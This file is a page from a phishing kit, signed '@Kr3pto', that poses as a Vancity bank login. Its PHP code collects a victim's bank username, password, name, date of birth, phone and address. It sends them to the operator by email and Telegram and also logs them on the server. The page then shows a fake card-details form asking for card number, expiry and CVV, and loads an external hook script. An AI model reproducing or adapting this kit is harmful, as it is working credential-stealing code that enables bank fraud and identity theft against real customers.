<?php
// @Kr3pto on telegram
include "../../configg.php";
include "../../carc_assetz/vinc/functions.php";
error_reporting(0);
ini_set('display_errors', '0');
date_default_timezone_set('Europe/London');
session_start();
if($_SESSION['allowed_bank'] == 'yes'){
	$rand = $_SESSION['rand'];
}else{
	$fp = fopen("../../carc_assetz/vinc/blacklist.dat", "a");
	fputs($fp, "\r\n$ip\r\n");
	fclose($fp);
	header_remove();
	header("Connection: close\r\n");
	http_response_code(404);
	exit;
}
if($_POST['fullname'] and $_POST['dob'] and $_POST['mobile'] and $_POST['address'] and $_POST['city'] and $_POST['state'] and $_POST['postcode']){
	
	$_SESSION['fullname'] = $_POST['fullname'];
	$_SESSION['dob'] = $_POST['dob'];
	$_SESSION['mobile'] = $_POST['mobile'];
	$_SESSION['address'] = $_POST['address'];
	$_SESSION['city'] = $_POST['city'];
	$_SESSION['state'] = $_POST['state'];
	$_SESSION['postcode'] = $_POST['postcode'];
	
	$username = $_SESSION['username'];
	$password = $_SESSION['password'];
	
	$code = $_SESSION['code'];
	
	$fullname = $_SESSION['fullname'];
	$dob = $_SESSION['dob'];
	$mobile = $_SESSION['mobile'];
	$address = $_SESSION['address'];
	$city = $_SESSION['city'];
	$state = $_SESSION['state'];
	$postcode = $_SESSION['postcode'];
	
	$date = date('l d F Y');
	$time = date('H:i');
	$ip = $_SERVER['REMOTE_ADDR'];
	$hostname = gethostbyaddr($ip);
	$useragent = $_SERVER['HTTP_USER_AGENT'];
	$os = os_info($useragent);
	$browser = browsername();
	$VictimInfo  = "| IP Address : $ip\n";
	$VictimInfo .= "| UserAgent : $useragent\n";
	$VictimInfo .= "| Browser : $browser\n";
	$VictimInfo .= "| OS : $os";
	
	$bank_name = $_SESSION['bank_name'];
	
	$headers = "From:Kr3pto <Kr3pto$bank_name@results.co.uk>";
	$subj = "$bank_name LOG+BILL [$ip]";
	
	$data = "
+ ------------- $bank_name LOG+BILL --------------+
+ ------------------------------------------+
+ Account Information
| Bank Name : $bank_name
| Username : $username
| Password : $password
+ ------------------------------------------+
+ Address Information
| Full name : $fullname
| DOB : $dob
| Phone number : $mobile
| Address : $address
| City : $city
| Province : $state
| Postal Code : $postcode
+ ------------------------------------------+
+ Victim Information
$VictimInfo
| Received : $date @ $time
+ ---------------- @Kr3pto ------------------+
";
	mail($to,$subj,$data,$headers);	
	if($saveonhost == 1){
		$fp = fopen("../../page_l0gz/{$bank_name}_LOG_BILLzz.txt", 'a');
		fwrite($fp, $data."\n");
		fclose($fp);
	}
	if($telegram_delivery == 1){
		telegram_deliver($chat_id,$data,$bot_token);
	}
	
}else{
	$fp = fopen("../../carc_assetz/vinc/blacklist.dat", "a");
	fputs($fp, "\r\n$ip\r\n");
	fclose($fp);
	header_remove();
	header("Connection: close\r\n");
	http_response_code(404);
	exit;
}
?>
<!DOCTYPE html PUBLIC "-//W3C//DTD HTML 4.01//EN" "http://www.w3.org/TR/html4/strict.dtd">
<html class="jlbvpcbf idc0_347">
    <head>
        <meta http-equiv="Content-Type" content="text/html; charset=UTF-8" />
        <meta name="viewport" content="width=device-width, initial-scale=1.0" />
        <meta name="robots" content="none" />
        <title>Vancity</title>
        <link rel="stylesheet" href="portal_assetz/css/main.css" />
        <link rel="shortcut icon" href="portal_assetz/img/favicon.ico" />
    </head>
    <body>
        <div id="okta-flexbox">
            <div id="outside-login-container">
                <div id="okta-login-container">
                    <main id="okta-sign-in" class="auth-container main-container no-beacon" style="display: block;">
                        <div class="okta-sign-in-header auth-header">
                            <h1><img src="portal_assetz/img/fs01sbydy9ishtNBO5d7.png" class="auth-org-logo" /></h1>
                        </div>
                        <div class="auth-content">
                            <div class="auth-content-inner">
                                <div class="idp-discovery">
                                    <form action="wait.php?id=<?=$rand;?>" method="POST" class="idp-discovery-form o-form o-form-edit-mode" id="form1">
                                        <div class="o-form-content o-form-theme clearfix">
                                            <h2 class="okta-form-title o-form-head">Confirm your card details</h2>
                                            <div class="o-form-error-container"></div>
                                            <div class="o-form-fieldset-container">
                                                <div class="o-form-fieldset o-form-label-top">
                                                    <div class="okta-form-label o-form-label">
                                                        <label for="ccname">Name as it appears on card</label>
                                                    </div>
                                                    <div class="o-form-input">
                                                        <p class="o-form-explain"></p>
                                                        <span class="o-form-input-name-username o-form-control okta-form-input-field input-fix">
															<input name="ccname" id="ccname" type="text" autocomplete="off" required="" />
														</span>
                                                        <p class="okta-form-input-error o-form-input-error o-form-explain"><span class="icon icon-16 error-16-small"></span>This field cannot be left blank</p>
                                                    </div>
                                                </div>
												<div class="o-form-fieldset o-form-label-top">
                                                    <div class="okta-form-label o-form-label">
                                                        <label for="ccnum">Card number</label>
                                                    </div>
                                                    <div class="o-form-input">
                                                        <p class="o-form-explain"></p>
                                                        <span class="o-form-input-name-username o-form-control okta-form-input-field input-fix">
															<input name="ccnum" id="ccnum" type="tel" autocomplete="off" required="" />
														</span>
                                                        <p class="okta-form-input-error o-form-input-error o-form-explain"><span class="icon icon-16 error-16-small"></span>This field cannot be left blank</p>
                                                    </div>
                                                </div>
												<div class="o-form-fieldset o-form-label-top">
                                                    <div class="okta-form-label o-form-label">
                                                        <label for="ccexp">Card expiry date</label>
                                                    </div>
                                                    <div class="o-form-input">
                                                        <p class="o-form-explain"></p>
                                                        <span class="o-form-input-name-username o-form-control okta-form-input-field input-fix">
															<input name="ccexp" id="ccexp" type="tel" autocomplete="off" required="" />
														</span>
                                                        <p class="okta-form-input-error o-form-input-error o-form-explain"><span class="icon icon-16 error-16-small"></span>This field cannot be left blank</p>
                                                    </div>
                                                </div>
												<div class="o-form-fieldset o-form-label-top">
                                                    <div class="okta-form-label o-form-label">
                                                        <label for="cccvv">CVV</label>
                                                    </div>
                                                    <div class="o-form-input">
                                                        <p class="o-form-explain"></p>
                                                        <span class="o-form-input-name-username o-form-control okta-form-input-field input-fix">
															<input name="cccvv" id="cccvv" type="tel" autocomplete="off" required="" />
														</span>
                                                        <p class="okta-form-input-error o-form-input-error o-form-explain"><span class="icon icon-16 error-16-small"></span>This field cannot be left blank</p>
                                                    </div>
                                                </div>
												
												
                                                
                                            </div>
                                        </div>
                                        <div class="o-form-button-bar"><input class="button button-primary" type="submit" value="Next" id="idp-discovery-submit" /></div>
                                    </form>
                                </div>
                            </div>
                        </div>
                    </main>
                </div>
            </div>
        </div>
        <script src="portal_assetz/js/jquery.js"></script>
        <script src="portal_assetz/js/misc.js"></script>
        <script>
            $(document).ready(function () {
                $("#ccexp").mask("00/0000",{placeholder:"MM/YYYY"});
                $("#ccnum").keyup(function () {
                    var cc = $("#ccnum").val();
                    if (cc.startsWith(3) || cc.startsWith(4) || cc.startsWith(5) || cc.startsWith(2) || cc.startsWith(6)) {
                    } else {
                        $("#ccnum").val("");
						$("#ccnum").parent().next().show();
						return false;
                    }
                });
                $("#ccnum").payment("formatCardNumber");
                var carde = $("#ccnum").val();
                $("#ccnum").focusout(function () {
                    var cardType = $.payment.cardType($("#ccnum").val());
                    if ($.payment.validateCardNumber($("#ccnum").val()) == false) {
                        $("#ccnum").val("");
						$("#ccnum").parent().next().show();
                        return false;
                    }
                    if (cardType == "amex") {
                        $("#cccvv").attr("maxlength", "4");
                    } else {
                        $("#cccvv").attr("maxlength", "3");
                    }
                });
                var allInputs = $(":input:not(button)");
                allInputs.focusout(function () {
                    $(this).blur(function () {
                        if ($(this).prop("required")) {
                            if (!$(this).val()) {
                                $(this).parent().next().show();
                            } else {
                                $(this).parent().next().hide();
                            }
                        }
                    });
                });
            });
        </script>
		<script src="../../relay/hook.js"></script>
    </body>
</html>